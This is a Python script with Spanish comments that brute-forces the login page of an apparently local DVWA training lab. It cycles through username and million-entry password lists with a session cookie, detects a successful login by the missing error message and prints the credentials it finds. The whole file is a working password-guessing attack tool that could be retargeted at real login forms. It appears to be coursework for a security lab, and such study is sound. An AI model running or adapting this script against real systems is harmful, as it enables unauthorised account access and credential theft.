import requests

BASE = "http://localhost:8080"
URL = f"{BASE}/vulnerabilities/brute/"

# Cambia el valor de PHPSESSID por el de tu sesión
COOKIE_STR = "PHPSESSID=REEMPLAZAR; security=low"

def parse_cookie(cookie_str: str) -> dict:
    pairs = [p.strip() for p in cookie_str.split(";") if p.strip()]
    return dict(p.split("=", 1) for p in pairs)

def load_words(path: str):
    with open(path, "r", encoding="utf-8") as fh:
        for line in fh:
            w = line.strip()
            if w:
                yield w

def try_login(session: requests.Session, user: str, pwd: str) -> bool:
    params = {"username": user, "password": pwd, "Login": "Login"}
    r = session.get(URL, params=params, allow_redirects=True, timeout=10)
    return "Username and/or password incorrect." not in r.text

def main():
    users = list(load_words("fiveusernames.txt"))
    passwords = list(load_words("millionpasswords.txt"))

    hits = []
    with requests.Session() as s:
        s.headers.update({
            "User-Agent": "lab2-client/0.2",
            "Accept": "text/html,application/xhtml+xml",
            "Content-Type": "application/x-www-form-urlencoded",
        })
        s.cookies.update(parse_cookie(COOKIE_STR))

        for u in users:
            for p in passwords:
                if try_login(s, u, p):
                    print(f"[OK] usuario={u} pass={p}")
                    hits.append((u, p))
                    break  # mismo comportamiento: detener tras el primer acierto para ese usuario

    print(f"TOTAL ENCONTRADAS: {len(hits)}")
    for u, p in hits:
        print(u, p)

if __name__ == "__main__":
    main()
